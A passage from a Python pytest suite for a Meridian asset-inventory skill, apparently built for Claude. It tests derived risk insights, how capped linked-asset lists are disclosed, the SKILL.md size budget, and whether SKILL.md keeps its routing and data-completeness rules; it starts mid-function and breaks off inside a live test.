    check("...and the report does not say no action", no_action in r, False)
    check("...it says to find out what drives the score, and that Meridian names no factor",
          (len(r), "driving this asset's risk score" in r[0], "reports no risk factor" in r[0]), (1, True, True))
    f, r = insights({}, risk={"level": "3-high", "factors": ["Vulnerabilities", "Internet Exposure", "", None]})
    check("when Meridian reports factors, the step starts from them",
          (len(r), "Vulnerabilities, Internet Exposure" in r[0], "no risk factor" in r[0]), (1, True, False))
    f, r = insights({}, risk={"level": "3-high", "dataClass": "Confidential"})
    check("a finding that carries no action does not bring 'no action' back on a top-tier asset",
          (len(f), no_action in r, "driving this asset's risk score" in r[0]), (2, False, True))
    f, r = insights({"kevCount": 3}, risk={"level": "3-high"})
    check("a top-tier asset with a real action keeps that action, and gains no second one",
          (len(r), "Patch the 3 known-exploited" in r[0]), (1, True))
    _, r = insights({}, risk={"level": "1-low"})
    check("an asset outside the top tier with nothing to act on still says so", r, [no_action])

    def user(level):
        return m._derive_insights({"type": "user", "risk": {"level": level, "ranking": 99, "factors": []},
                                   "threats": {}, "identity": {"emails": []}, "linkedAssets": [],
                                   "stability": {}, "posture": {"nonCompliance": [], "mfa": []}})

    f, r = user("3-high")
    check("a top-tier user with nothing else is not told no action either",
          (any("top risk tier" in x for x in f), no_action in r, "driving this user's risk score" in r[0]),
          (True, False, True))
    check("a user outside the top tier with nothing to act on still says so", user("1-low")[1], [no_action])


def test_linked_assets_cap(m, monkeypatch):
    """A user profile's `linkedAssets` is unbounded -- measured live, one identity with 30 linked
    assets was 46% of a 13,040-char profile. Same shape of fix as `_vuln_summary` above: counts and
    findings come from the FULL fetched list, only the serialized array is capped, and the cap is
    disclosed rather than silent. Also covers a pre-existing gap found alongside it: the fetch itself
    is capped at PROFILE_LINKED_ASSETS_FETCH_CAP with no signal when a busier identity exceeds it.
    """

    def asset(i, encrypted="1"):
        return {"Asset_Name": "ASSET%02d" % i, "Risk_Score": float(i), "Risk_Level": "3-high" if i >= 41 else "1-low",
                "OS": "Ubuntu 22.04", "IP_Address": ["10.0.0.%d" % i], "Count_KEV": 0,
                "Is_Encrypted": encrypted, "Data_Classification": "Internal", "High_Risk_User": []}

    # 55 assets are linked; the fetch itself only returns 50 (its own page-size ceiling) -- and the
    # lowest-risk one of those 50 is the only unencrypted asset, so it lands OUTSIDE the top 10 shown
    # by default. If insights were derived from the truncated display list instead of the full fetch,
    # this asset's "unencrypted" finding would silently disappear.
    fetched_assets = [asset(i, encrypted=("0" if i == 1 else "1")) for i in range(1, 51)]
    user = {"Owner_Name": "SVC", "displayName": "Service Account", "Risk_Score": 50, "Risk_Level": "3-high",
            "Asset_Name": ["ASSET%02d" % i for i in range(1, 56)]}

    def fake_call(method, endpoint, body=None, retries=1):
        if "/change" in endpoint:
            return []
        if (body or {}).get("table") == "asset":
            return {"totalRecords": 55, "data": fetched_assets}
        return {"totalRecords": 1, "data": [user]}

    monkeypatch.setattr(m, "call", fake_call)
    out = m.build_profile("SVC", "user")
    detailed = m.build_profile("SVC", "user", linked_detail=True)

    check("linkedAssetsTotal is the true count, not what was fetched", out["linkedAssetsTotal"], 55)
    check("linkedAssetsShown is capped to the default", out["linkedAssetsShown"], m.PROFILE_LINKED_ASSETS_SHOW)
    check("the cap is disclosed", out["linkedAssetsTruncated"], True)
    check("the serialized array matches the disclosed count", len(out["linkedAssets"]), m.PROFILE_LINKED_ASSETS_SHOW)
    check("shown assets are sorted worst-first by risk",
          [a["risk"] for a in out["linkedAssets"]], sorted((float(i) for i in range(41, 51)), reverse=True))
    check("the lowest-risk (unencrypted) asset is excluded from the capped view",
          "ASSET01" in [a["asset"] for a in out["linkedAssets"]], False)
    # The regression guard: the one unencrypted asset never makes the top-10 display, so this finding
    # only exists if _derive_insights ran on the full 50, not the capped 10.
    check("...but its finding survives anyway, because insights ran on the full fetched list",
          any("1 linked asset(s) are unencrypted" in f for f in out["findings"]), True)
    check("note names the escape hatch", "--linked-detail" in out["note"], True)
    check("...and both counts", ("55" in out["note"], "50" in out["note"]), (True, True))

    check("--linked-detail shows every fetched asset, not just the top 10", detailed["linkedAssetsShown"], 50)
    check("...still disclosing the fetch-level gap this is NOT a fix for", detailed["linkedAssetsTruncated"], True)
    check("...naming the page-size ceiling, not the display cap", "page-size ceiling" in detailed["note"], True)
    check("...since --linked-detail is already in effect, it isn't suggested again",
          "--linked-detail" in detailed["note"], False)

    # Small case: nothing to cap, nothing to disclose.
    def fake_call_small(method, endpoint, body=None, retries=1):
        if "/change" in endpoint:
            return []
        if (body or {}).get("table") == "asset":
            return {"totalRecords": 2, "data": [asset(1), asset(2)]}
        return {"totalRecords": 1, "data": [dict(user, Asset_Name=["ASSET01", "ASSET02"])]}

    monkeypatch.setattr(m, "call", fake_call_small)
    small = m.build_profile("SVC", "user")
    check("under the cap: nothing is truncated", small["linkedAssetsTruncated"], False)
    check("...and there is nothing to say about it", "note" in small, False)
    check("...the total matches what's shown", (small["linkedAssetsTotal"], small["linkedAssetsShown"]), (2, 2))

    # Zero linked assets: `assets` is empty before any asset-table call is made at all.
    def fake_call_zero(method, endpoint, body=None, retries=1):
        if "/change" in endpoint:
            return []
        return {"totalRecords": 1, "data": [dict(user, Asset_Name=[])]}

    monkeypatch.setattr(m, "call", fake_call_zero)
    zero = m.build_profile("SVC", "user")
    check("no linked assets is zero, not an error", (zero["linkedAssetsTotal"], zero["linkedAssetsShown"]), (0, 0))
    check("...and not flagged as truncated", zero["linkedAssetsTruncated"], False)

    # --- the rendered cells: the stat card and ASCII header must show the TRUE total ----------------
    # Reading len(linkedAssets) directly would have silently regressed the "Linked assets" stat card
    # (and the ASCII header) to the capped count the moment the cap above shipped.
    shown_assets = [{"asset": "A%d" % i, "level": "1-low", "os": "Win", "risk": 50 - i, "ip": [],
                     "kev": None, "encrypted": 1.0, "otherHighRiskUsers": []} for i in range(3)]
    profile_dict = {"type": "user", "identity": {"ownerName": "U1", "displayName": "U1", "emails": []},
                    "risk": {"score": 10.0, "level": "1-low", "factors": []}, "posture": {}, "threats": {},
                    "stability": {"oscillating": False}, "linkedAssets": shown_assets,
                    "linkedAssetsTotal": 30, "linkedAssetsShown": 3, "linkedAssetsTruncated": True,
                    "note": "Showing the 3 highest-risk of 30 fetched linked assets."}
    _, cards, body = m._profile_html(profile_dict)
    check("stat card shows the TRUE total", "<div class='n'>30</div>" in cards, True)
    check("...never the capped array length", "<div class='n'>3</div>" in cards, False)
    check("report body discloses how many of the total are shown", "Showing 3 of 30 linked assets" in body, True)

    ascii_out = m._ascii_blast_radius(profile_dict)
    check("ascii header discloses the cap too", "showing 3 of 30" in ascii_out, True)


def test_skill_frontmatter():
    """The skill's own frontmatter must be importable. This is not a style check.

    A description over the 1024-character cap makes Claude reject the skill at import, so every user
    on that version loses the skill entirely -- and because SKILL.md is a behaviour contract rather
    than code, no existing test looked at it. It went over one capability sentence at a time."""
    fm = _skill_frontmatter()
    n = len(fm["description"])
    check("description is present", n > 0, True)
    check("description is within the %d-char import limit (is %d)" % (SKILL_DESCRIPTION_MAX, n),
          n <= SKILL_DESCRIPTION_MAX, True)
    # Headroom, so the next capability blurb fails the suite rather than the import. Tightened from 95%
    # to 90% after the description was measured at 966 -- six characters under the 95% line, i.e. the
    # guard was one clause away from firing and would have had to be argued with mid-feature. 90% of
    # 1024 is 921. Every capability blurb added later costs characters, so the prose around it has to
    # give some back.
    check("...with room to grow (<= 90% of the cap)", n <= int(SKILL_DESCRIPTION_MAX * 0.90), True)
    check("name is within its %d-char limit" % SKILL_NAME_MAX, len(fm["name"]) <= SKILL_NAME_MAX, True)
    check("name is the folder identifier", fm["name"], "meridiancs")
    # The routing surface the description exists to provide must survive any future trimming.
    for term in ("Meridian", "Lucidum", "asset inventory", "SmartLabels", "risk", "connectors",
                 "alert", "HR systems", "managers", "Dayforce", "BambooHR"):
        check("description still triggers on %r" % term, term.lower() in fm["description"].lower(), True)
    check("...and on change-over-time phrasing",
          any(t in fm["description"].lower() for t in ("trend", "changed over time")), True)


# SKILL.md is loaded whole into every session, so its size is a cost every user pays before asking
# anything. It was compressed to 58,062 bytes in v2.23.0 and called settled; by v2.32.0 it was 76,881,
# a third larger, grown one rule at a time with nothing counting. Moving the conditionally-needed
# prose to references/ and rendering the coverage summary in the script brought it to 61,495.
SKILL_BODY_MAX = 64000


def test_skill_body_budget():
    """SKILL.md stays under a byte budget, so growing it is a decision instead of an accident.

    Not a style check, and not a reason to cut a rule. When this fails, the question is whether the
    new text is needed in EVERY session. If it only matters when something specific happens (a state,
    a verb, a flag in the output), it belongs in a reference behind an imperative pointer, the way
    launch.md, stacks.md and connectors.md are, with its guard reading it through skill_with(). If it
    really is needed every time, raise the number here and say why in the commit: the budget exists
    to make that visible, not to forbid it. Measured on LF-normalised bytes, the form that ships
    (make-package.py writes LF whatever the checkout holds)."""
    n = len(open(SKILL_MD, "rb").read().replace(b"\r\n", b"\n"))
    check("SKILL.md is within its %d-byte budget (is %d)" % (SKILL_BODY_MAX, n), n <= SKILL_BODY_MAX, True)


def test_hr_routing():
    """SKILL.md routes HR / Human Resources questions to `hr`, with the "no HR data" rule attached.

    The failure this exists for is one sentence said to users who had an HR connector enabled: "you
    don't have HR data". It came from the model, not the code -- nothing in SKILL.md tied "HR" or
    "manager" to Dayforce, BambooHR or ADP, and the paths it did take (the connector group, a search
    for the product name, a sampled breakdown) all return nothing for an HR source. SKILL.md is prose
    the model follows, so no behaviour test can notice that routing being dropped. This asserts it in
    both directions: the question reaches the verb, AND the rules that keep it from being answered
    wrongly travel with it.
    """
    body = open(SKILL_MD, encoding="utf-8").read()
    flat = " ".join(body.split())
    check("the verb table routes HR questions to `hr`",
          "Human Resources systems" in flat and "`meridian.py hr` **first**" in flat, True)
    check("...naming the systems a user actually says", all(s in flat for s in (
        "Dayforce", "BambooHR", "ADP", "Workday", "UKG")), True)
    check("...and manager/employee questions", "managers, employees, hires or terminations" in flat, True)
    check("the rule: 'no HR data' only from its state",
          '"you have no HR data" may only come from its `state`' in flat, True)
    check("...explaining why nothing else can say it (group, name, sample)", all(s in flat for s in (
        "Identity Access Management", "`dayforce_employee`", "samples")), True)
    for st in ("has_data", "configured_no_data", "configured_disabled", "none_configured", "unknown"):
        check("...covering state %s" % st, "`%s` —" % st in flat, True)
    check("...forbidding 'no HR system' when the connector exists but isn't delivering",
          "Never tell the user they have no HR system." in flat, True)
    check("...and 'none' when the check failed", "never that there is none" in flat, True)
    check("...and saying the core manager fields are not HR-only", "not HR-only" in flat, True)
    with open(os.path.join(os.path.dirname(SKILL_MD), "references", "scripts.md"), encoding="utf-8") as f:
        ref = " ".join(f.read().split())
    check("scripts.md documents the verb and its states",
          "`hr` — **which HR systems feed this stack" in ref and "`configured_no_data`" in ref, True)


def test_risk_model_routing():
    """SKILL.md carries Meridian's risk model, and field-map.md carries the measurements behind it.

    The skill used to describe `Risk_STD` as a 0-100 percentile "good for top X%" (under 1% of records
    sit at >= 90, so that answer is wrong by an order of magnitude), guess `2-medium` was rare, and
    colour its own worked example by raw score. Measured on two stacks, `Risk_Level` is a band of
    `Risk_STD` with no exceptions, the raw score's scale differs per table, and most of one stack's
    `1-low` assets had no risk factor at all. Each of those misreadings produces a confident wrong
    answer, and SKILL.md is prose, so only a guard like this notices one being dropped. Phrases are
    ones both field-map variants share, so the public tree's copy of this test passes too."""
    flat = " ".join(open(SKILL_MD, encoding="utf-8").read().split())
    check("SKILL.md has the risk-model step", "**Read risk the way Meridian defines it**" in flat, True)
    check("...stating the tier bands", "`3-high` ≥ 90, `2-medium` 50 to < 90" in flat, True)
    check("...ordering by score, tiering by level, never thresholding the raw score",
          "**Order by `Risk_Score`, tier by `Risk_Level`, and never threshold or compare raw scores**"
          in flat, True)
    check("...that Risk_STD is not a percentile", "**`Risk_STD` is not a percentile**" in flat, True)
    check("...that an unscored record is not assessed low",
          "had no risk factor identified; it was not assessed low." in flat, True)
    check("...checking customer overlays before naming a ranking", "`labels --search risk` first" in flat, True)
    check("the colour rule no longer offers a raw-score threshold",
          "(or a threshold on the numeric score)" in flat, False)
    with open(os.path.join(os.path.dirname(SKILL_MD), "references", "field-map.md"), encoding="utf-8") as f:
        ref = " ".join(f.read().split())
    check("field-map.md has the risk model", "## Risk model (both asset and user)" in ref, True)
    check("...with the band table", "| `3-high` | ≥ 90 | 🔴 |" in ref and "| `1-low` | < 50 | 🟢 |" in ref, True)
    check("...saying Risk_STD is a band source, not a percentile",
          "**a band of `Risk_STD`**" in ref and "**It is not a population percentile:**" in ref, True)
    check("...and never calling it one", "0–100 percentile" in ref, False)
    check("...naming the factor vocabulary", "High Risk Assets Associated" in ref and "Not Encrypted" in ref, True)


def test_alert_routing():
    """SKILL.md's routing to `alerts`, and the semantics that must travel with it.

    `alerts` shipped dormant on purpose -- built in PR #65, routed only once the two parked decisions
    were settled from real history. Routing it is the moment its failure mode becomes reachable by a
    natural-language question, and that failure mode is a specific sentence: reporting a rule that
    could not be tested as one that passed. No behaviour test can catch SKILL.md losing that sentence,
    because SKILL.md is prose the model follows rather than code anything executes -- the same gap that
    let the frontmatter description grow past its import cap unnoticed.

    So this asserts the contract in both directions: the routing exists, AND the rules that stop it
    being answered wrongly exist alongside it."""
    body = open(SKILL_MD, encoding="utf-8").read()

    # Routing: a question has to be able to reach the verb at all.
    check("the verb table routes rule creation", "alerts add" in body, True)
    check("...and evaluation", "alerts eval" in body, True)
    check("...and delivery", "alerts notify" in body, True)

    # The load-bearing semantics. An unevaluable rule read as a passing one is the whole reason this
    # feature has three verdicts instead of two.
    low = body.lower()
    check("SKILL.md says unevaluable is not a pass",
          "unevaluable` is **not** a pass" in body or "not a pass" in low, True)
    check("...and that the exit code is a bit field", "bit field" in low, True)
    check("...and that an empty rule set is not an all-clear", "nothingchecked" in low, True)
    # A `clear` verdict sitting on top of connectors that are still failing is the reassuring-omission
    # case the degraded-context fix was written for; the routing must carry it or the fix is invisible.
    check("...and that standing state is reported, not just change", "stillFailing" in body, True)
    check("...naming the unknown-vs-zero field", "stillDegradedUnknown" in body, True)
    check("...and that absence is never zero", "**never** zero" in body, True)

    # The reference doc the routing points at has to actually document the verb.
    ref = os.path.join(os.path.dirname(HERE), "references", "trend-verbs.md")
    doc = open(ref, encoding="utf-8").read() if os.path.isfile(ref) else ""
    check("trend-verbs.md documents the alerts verb", "### Alerts" in doc, True)
    check("...including the exit-code table", "| 12 | both |" in doc, True)
    check("...and that eval makes no API calls", "no API calls" in doc, True)
    check("...and that webhook/SMTP config is env-var only",
          "MERIDIAN_ALERT_SLACK_WEBHOOK" in doc, True)
    check("...and that delivery is on-change", "on-change only" in doc.lower(), True)
    # The Teams shape is a documented guess. If that caveat is ever dropped the doc starts asserting
    # something nobody verified.
    check("...and that the Teams payload is still flagged unverified", "unverified" in doc.lower(), True)
    # A Workflows webhook answers 202 before the flow runs, whatever it then does with the body, so
    # a doc that let 202 read as "delivered" would bless the silent failure the old shape had.
    check("...and that a 202 is not proof of delivery", "a 202 is not proof of" in " ".join(doc.split()), True)


def test_skill_rule_survival():
    """Every rule in SKILL.md's verb section that stops a confident wrong answer.

    SKILL.md is prose the model follows rather than code anything executes, so no behaviour test can
    notice a rule being dropped from it -- the gap that let the frontmatter description grow past its
    import cap, and the reason test_alert_routing exists. This is that guard widened from one verb to
    all of them, because the section was compressed: the measured evidence behind each rule moved out
    to the reference that already carried it in more depth, and what had to survive is the imperative.

    A rule here is not advice. Each one is the difference between an answer and a *reassuring* wrong
    answer -- a partial breakdown read as whole, an uncaptured metric read as zero, an untested alert
    read as passing, a failed label lookup read as "no such label". Those all fail silently and in the
    direction nobody investigates, which is why they live in the always-loaded body and not behind a
    pointer.

    Both directions, as with test_alert_routing: the imperative is in SKILL.md, AND the reference it
    defers to actually carries the reasoning. A pointer at a doc that does not explain the rule is
    worse than no pointer -- it reads as though the justification was checked."""
    raw = open(SKILL_MD, encoding="utf-8").read()
    # Matched against a whitespace-normalised copy on purpose. These are rules, not display
    # templates, so where a sentence happens to wrap is noise -- unlike references/welcome.md, which
    # IS echoed verbatim and whose test is deliberately wrap-sensitive. Normalising costs nothing in
    # detection: a deleted rule is still absent from the normalised text. It only stops a reflow
    # failing the build for a rule that is still there, which would train the next person to
    # "fix" it by loosening the assertion.
    body = " ".join(raw.split())

    # (what the rule prevents, the text that has to survive)
    rules = [
        # -- the customer's own vocabulary; a failed lookup must not read as "no such label" --------
        ("business terms resolve to SmartLabels first", "SmartLabels before reaching for a generic field"),
        ("a failed label lookup is flagged", "fieldMetadataUnavailable"),
        ("...and is never reported as the label not existing", "never that the label doesn't exist"),
        ("an index-only label listing is marked", "purposeOmitted"),

        # -- cache age, so an hour-old verdict is never presented as current ------------------------
        ("a served answer is identifiable", "fromCache"),
        ("...with an age, so staleness is statable", "cacheAgeSeconds"),
        ("snapshots are never served from cache", "Snapshots are always measured, never served"),

        # -- a partial breakdown presented as the whole picture -------------------------------------
        ("a breakdown states its own completeness", "complete"),
        ("...naming the records it could not place", "unaccountedRecords"),
        ("...and refusing to bless an over-count", "overcountedRecords"),
        ("...and saying when only the largest values were counted", "groupsCapped"),
        ("matches with no value for the field are not read as absent",
         "`recordsWithoutField` above 0 means that many matches have no value and sit in no group"),
        ("...and a group's percent is not quoted against the wider population",
         "group's `percent` is of `total`, not `whereTotal`"),

        # -- profile: the analysis is in the payload, and absence is not zero -----------------------
        ("profile's own analysis is what gets presented", "recommendations"),
        ("...without paying for a PDF to reach it", "don't render a PDF just to get them"),
        ("an unscored CVE is not a low one", 'never "low" and never 0'),
        ("an unfixable vulnerability is quoted as such", "notFixableCount"),
        ("...alongside exploitability", "highEpssCount"),
        ("the per-CVE array is not fetched to answer a question", "Don't pass `--vuln-detail`"),

        # -- reports: nothing is summed across subjects that would double-count ---------------------
        ("a multi-subject report totals nothing across subjects", "Nothing is totalled across subjects"),
        ("a digest that quietly shrank says so", "sectionsUnavailable"),

        # -- trends: the three flags that make a percentage meaningless -----------------------------
        ("a movement under changed coverage is not a real change", "coverageChanged"),
        ("too little history is not a flat line", "insufficientHistory"),
        ("unreadable coverage computes nothing", "unverifiable"),
        ("a top-N scope is a window, not the inventory", "cutoffMoved"),
        ("an uncaptured metric is unknown, not zero", "notTracked"),
        ("...and is never rendered as one", "flat line"),
        ("a refused metric registration is explained", "registrationRefused"),
        ("a trended figure is a metric, not a breakdown", "Prefer a metric over a breakdown"),

        # -- alerts: an untested condition is not a passing one -------------------------------------
        ("an untestable alert is not a passing one", "unevaluable"),
        ("standing failures are reported, not just movement", "stillFailing"),
        ("an unrecorded degraded set is unknown, not zero", "stillDegradedUnknown"),
        ("the noisier alert flag stays opt-in", "--include-degraded"),

        # -- the global one: pacing only works if everything goes through the script ----------------
        ("every call is paced through the script", "Route all HTTP through"),
    ]
    for why, frag in rules:
        check("SKILL.md still says: %s" % why, frag in body, True)

    # The routing table is the other half: a rule cannot fire on a verb a question cannot reach.
    for verb in ("connect --with-connectors", "meridian.py top", "meridian.py list",
                 "meridian.py summary", "meridian.py profile", "meridian.py digest",
                 "meridian.py trend", "meridian.py report", "labels --search",
                 "metrics add", "alerts eval"):
        check("...and still routes %s" % verb, verb in body, True)

    # Compression moved evidence, it did not invent a destination. Every reference the section defers
    # to has to carry the reasoning -- a pointer at a doc that does not explain the rule reads as
    # though someone checked, which is worse than no pointer at all.
    refs = os.path.join(os.path.dirname(HERE), "references")
    scripts_doc = open(os.path.join(refs, "scripts.md"), encoding="utf-8").read()
    trend_doc = open(os.path.join(refs, "trend-verbs.md"), encoding="utf-8").read()
    reports_doc = open(os.path.join(refs, "reports.md"), encoding="utf-8").read()

    check("scripts.md carries the breakdown-completeness reasoning",
          "overcountedRecords" in scripts_doc and "groupsCapped" in scripts_doc, True)
    check("...including why recordsWithoutField is not folded into complete",
          "recordsWithoutField" in scripts_doc and "`complete` keeps" in " ".join(scripts_doc.split()), True)
    check("...and the --vuln-detail measurement", "--vuln-detail" in scripts_doc, True)
    check("...and the --select/--out payload figures", "229,000 tokens" in scripts_doc, True)
    check("trend-verbs.md carries the trend refusal flags",
          all(f in trend_doc for f in ("coverageChanged", "insufficientHistory",
                                       "unverifiable", "notTracked")), True)
    check("...and the three alert verdicts", "unevaluable" in trend_doc, True)
    check("reports.md documents the report verb", len(reports_doc.strip()) > 0, True)

    # Anything the section points at must exist; a dangling pointer is a rule with no evidence.
    import re as _re
    for target in sorted(set(_re.findall(r"\(references/([a-z-]+\.md)[^)]*\)", raw))):
        check("SKILL.md's link to references/%s resolves" % target,
              os.path.isfile(os.path.join(refs, target)), True)


def test_launch_references():
    """Conditional launch prose lives in references/, and SKILL.md must still send the model there.

    A failed connection's message, an applied update's line and the rules for changing stacks are
    needed in a minority of sessions, so the always-loaded body carries a pointer instead of the
    text. That trade has one way to go wrong, and it is silent: a pointer that is missing, vague or
    conditional on the wrong thing leaves the model to improvise in exactly the sessions where the
    wording matters, and an improvised error message still looks like an error message. The guards
    that pin the wording read it through skill_with(); this one pins the route."""
    skill = " ".join(open(SKILL_MD, encoding="utf-8").read().split())
    refs = os.path.join(os.path.dirname(SKILL_MD), "references")
    launch = " ".join(open(os.path.join(refs, "launch.md"), encoding="utf-8").read().split())
    stacks = " ".join(open(os.path.join(refs, "stacks.md"), encoding="utf-8").read().split())

    # The version check: every result that speaks is named as a reason to read, and the two rules
    # that apply to the results that DON'T speak stay in the body, since nothing sends the model
    # anywhere on those.
    sec = skill.split("## 0.5 Version check")[1].split("## 1. Connection setup")[0]
    for frag in ("`state` is `outdated`", "`whatsNew`", "`notice: true`",
                 "read [references/launch.md](references/launch.md) before you act or reply",
                 "say nothing at all", 'Never say "up to date"', "Don't re-run the check"):
        check("section 0.5 still says: %s" % frag[:44], frag in sec, True)
    for frag in ("selfupdate --apply", "Updated to meridiancs", "Keep that last clause",
                 "What's new in meridiancs", "can't check for updates", "MERIDIAN_NO_AUTOUPDATE",
                 '"applied": false'):
        check("launch.md carries the update wording: %s" % frag[:36], frag in launch, True)

    # The connection: the state table stays (it is what picks a template), template A stays (every
    # connected session uses it), and B-H are behind one pointer that covers every other state.
    sec = skill.split("## 1. Connection setup")[1].split("## 1.5 Data coverage")[0]
    check("section 1 keeps the state table", "| `state` | Meaning | Your response |" in sec, True)
    check("...and template A", "**A — connected**" in sec, True)
    check("...and sends every other state to the file",
          "every other state: read [references/launch.md](references/launch.md) before you reply" in sec, True)
    check("...with the one rule that can't wait for a read", "never write `config.json` yourself" in sec, True)
    for letter, state in zip("BCDEFGH", ("not_configured", "auth_error", "forbidden", "unreachable",
                                         "tls_untrusted", "token_unreadable", "stack_moved")):
        check("the state table still names template %s" % letter, "template %s" % letter in sec, True)
        check("launch.md has template %s" % letter, "**%s — %s" % (letter, state) in launch, True)
        check("...and SKILL.md no longer carries a second copy", "**%s — %s" % (letter, state) in skill, False)
    check("launch.md carries the save step", "stacks add --name" in launch and "--token -" in launch, True)

    # Stacks: `list` is the only one safe to run unread.
    check("section 1 sends stack changes to the file",
          "Before `stacks add`, `switch`, `rm` or `move`, read [references/stacks.md](references/stacks.md)" in sec, True)
    for frag in ("stacks switch prod", "stacks rm prod", "stacks move prod", "Never move a stack with `rm` + `add`",
                 "re-state the coverage"):
        check("stacks.md carries: %s" % frag[:36], frag in stacks, True)
    check("...and SKILL.md no longer carries a second copy", "Never move a stack with `rm` + `add`" in skill, False)


def test_launch_greeting():
    """The section 0 launch greeting, now a file rather than inline prose.

    SKILL.md tells the model to read references/welcome.md and echo it exactly. That trade -- the
    always-loaded body no longer carries a block it displays once -- moves a load-bearing verbatim
    string somewhere nothing was checking, and the failure it opens up is the worst shape available:
    an absent, emptied or excluded file leaves the launch step with nothing to echo, so the model
    improvises a greeting, and an improvised greeting still looks like a greeting. Nobody reports
    that as a bug. Same reason SKILL.md's frontmatter got a test -- a behaviour contract is not
    covered by tests that only read behaviour."""
    path = os.path.join(os.path.dirname(HERE), "references", "welcome.md")
    check("references/welcome.md exists", os.path.isfile(path), True)
    body = open(path, encoding="utf-8").read() if os.path.isfile(path) else ""
    check("...and is not empty", len(body.strip()) > 0, True)

    # "The file holds nothing but that greeting" is what makes "read it and echo it" safe to say.
    # Any explanatory prose added here would be displayed to the user as part of the welcome.
    lines = [l for l in body.strip().splitlines() if l.strip()]
    check("...and holds nothing but the quoted block",
          bool(lines) and all(l.startswith(">") for l in lines), True)

    # The connection instructions are the half a paraphrase rounds off. Without the role name or the
    # shown-only-once warning, a user follows the greeting to the end and still cannot connect.
    for frag in ("Welcome to Meridian for Claude", "FQDN", "API token", "Api_Users",
                 "Generate Token", "only once"):
        check("greeting still carries %r" % frag, frag in body, True)
    # This block ships in every release and the brief goes to customers: keep the sample a placeholder.
    check("...and the sample prompt stays a placeholder", "<person>" in body, True)

    # The usage disclaimer. It is the first thing a user reads each session, so it has to be
    # the first thing in the file -- a disclaimer that arrives after the pitch is a footnote,
    # and one that arrives after an answer is an apology. Position is the assertion, not just
    # presence: nothing else in this file would notice it sliding down the page.
    #
    # Its first half is the coverage caveat, and that half is the one with teeth. Every other
    # completeness guard in this repo exists because a missing input reads as a small number
    # rather than an error; the same is true one layer out, where the missing input is a dead
    # connector or a source nobody onboarded and no amount of care inside the skill can see it.
    # Each fragment sits on one line of the file on purpose: these are substring checks, so a
    # rewrap that splits one across lines fails here. That is the intended trade -- rewrapping
    # this block is editing a display template, and it should not pass unread.
    for frag in ("only as good as the data", "connectors feed it",
                 "Confirm your connectors are healthy", "outcomes are not guaranteed",
                 "outside the path this skill provides", "not professional advice"):
        check("disclaimer still carries %r" % frag, frag in body, True)
    check("...and still leads the greeting",
          body.index("Please read before you start") < body.index("Welcome to Meridian for Claude")
          if "Please read before you start" in body else False, True)

    # Section 0 must still route to the file, and must still demand it unaltered.
    skill = open(SKILL_MD, encoding="utf-8").read()
    sec = skill.split("## 0. Welcome message")[1].split("## 0.5")[0]
    check("section 0 points at the file", "references/welcome.md" in sec, True)
    check("...and still demands it exactly as written", "exactly as written" in sec, True)
    check("...and still forbids paraphrase", "paraphrase" in sec, True)
    check("...and still requires the disclaimer to lead", "must lead your output" in sec, True)
    check("...and still names the coverage caveat as part of it",
          "bounded by what the connectors actually feed" in sec, True)
    # Two copies of a verbatim greeting is one copy that drifts out of date.
    check("...and the body no longer inlines the greeting too",
          "Welcome to Meridian for Claude" in skill, False)


def test_retention(m, monkeypatch, capsys, tmp_path):
    """`snapshots list | prune` (design/trends.md phase 5). Pruning is never silent: a history that
    quietly loses its early end changes what a long trend MEANS, and the output looks identical."""
    tmp = tempfile.mkdtemp(dir=tmp_path)
    monkeypatch.setattr(m, "CFG_DIR", tmp)
    monkeypatch.setattr(m, "load_config", lambda: ("s.example", "tok", None))
    path = m._snapshots_path()
    s = m.snapshots_summary()
    check("an empty history reports zero, not an error", s["records"], 0)
    check("...and says there is no backfill", "no way to backfill" in s["note"], True)
    for i in range(1, 13):
        m.append_snapshot(_snap("2026-06-%02d" % i))
    s = m.snapshots_summary()
    check("list counts the records", s["records"], 12)
    check("...reports oldest and newest", (s["oldest"], s["newest"]), ("2026-06-01", "2026-06-12"))
    check("...the file size", s["bytes"] > 0, True)
    check("...the cap", s["cap"], 400)
    check("...and the distinct stack dates a trend can actually use", s["distinctStackDates"], 12)

    p = m.prune_snapshots(keep=5)
    check("prune keeps the newest N", p["kept"], 5)
    check("...and reports how many it dropped", p["dropped"], 7)
    check("...naming the range that is gone", p["droppedRange"],
          {"from": "2026-06-01", "to": "2026-06-07"})
    check("...and warning what that does to a trend", "unavailable rather than unchanged" in p["note"], True)
    recs, _ = m.load_snapshots()
    check("the newest N are what survived", [r["stackDate"] for r in recs],
          ["2026-06-%02d" % i for i in range(8, 13)])
    check("...and no temp file is left behind", os.path.exists(path + ".tmp"), False)
    p = m.prune_snapshots(keep=5)
    check("pruning an already-short history changes nothing", p["pruned"], False)
    check("...and says so rather than reporting a drop", "Nothing to prune" in p["note"], True)
    check("a keep of zero is refused", m.prune_snapshots(keep=0)["pruned"], False)

    # An unreadable line is dropped by the rewrite, so it is reported rather than vanishing.
    with open(path, "a", encoding="utf-8") as f:
        f.write("{ broken\n")
    p = m.prune_snapshots(keep=2)
    check("unreadable lines are named when the rewrite drops them",
          p["droppedUnreadable"][0]["reason"], "line is not valid JSON")
    check("...and the readable ones still prune correctly", p["kept"], 2)

    # The cap is enforced on capture too, and reported there.
    monkeypatch.setattr(m, "build_digest", lambda *a, **k: _snap_digest())
    monkeypatch.setattr(m, "SNAPSHOT_MAX_RECORDS", 4)
    for i in range(6):
        info = m.take_snapshot()
    check("an unattended cadence cannot grow the file forever", info["pruned"]["pruned"], True)
    check("...reporting the drop rather than trimming silently", info["pruned"]["dropped"] >= 1, True)
    check("...and the history holds the cap", info["historyRecords"], 4)

    # `snapshots list` flags a history that holds customer identifiers.
    rec = _snap("2026-07-01")
    rec["entities"] = {"scope": "top500:asset:Risk_Score", "namesStored": True, "saltId": "x",
                       "scores": {"PROD-DB-04": 1.0}}
    m.append_snapshot(rec)
    s = m.snapshots_summary()
    check("list counts entity records", s["withEntities"], 1)
    check("...and flags the ones holding identifiers", s["storingNames"], 1)
    check("...pointing at the permissions.deny protection",
          "permissions.deny" in s["privacyNote"], True)
    m.cmd_snapshots(argparse.Namespace(snapshots_cmd="list"))
    buf = capsys.readouterr().out
    check("the CLI prints the summary", json.loads(buf)["records"], s["records"])


@pytest.mark.live
def test_live():
    # Credentials go in through the env-var path, with HOME pointed at an empty directory. Run against
    # the real ~/.meridian, `connect` would migrate the operator's token files in place -- and a run
    # from a branch would leave them in a format the deployed skill on `main` may not read yet.
    mod = load_meridian()
    fqdn, stored, _ = mod.load_config()
    with tempfile.TemporaryDirectory() as home:
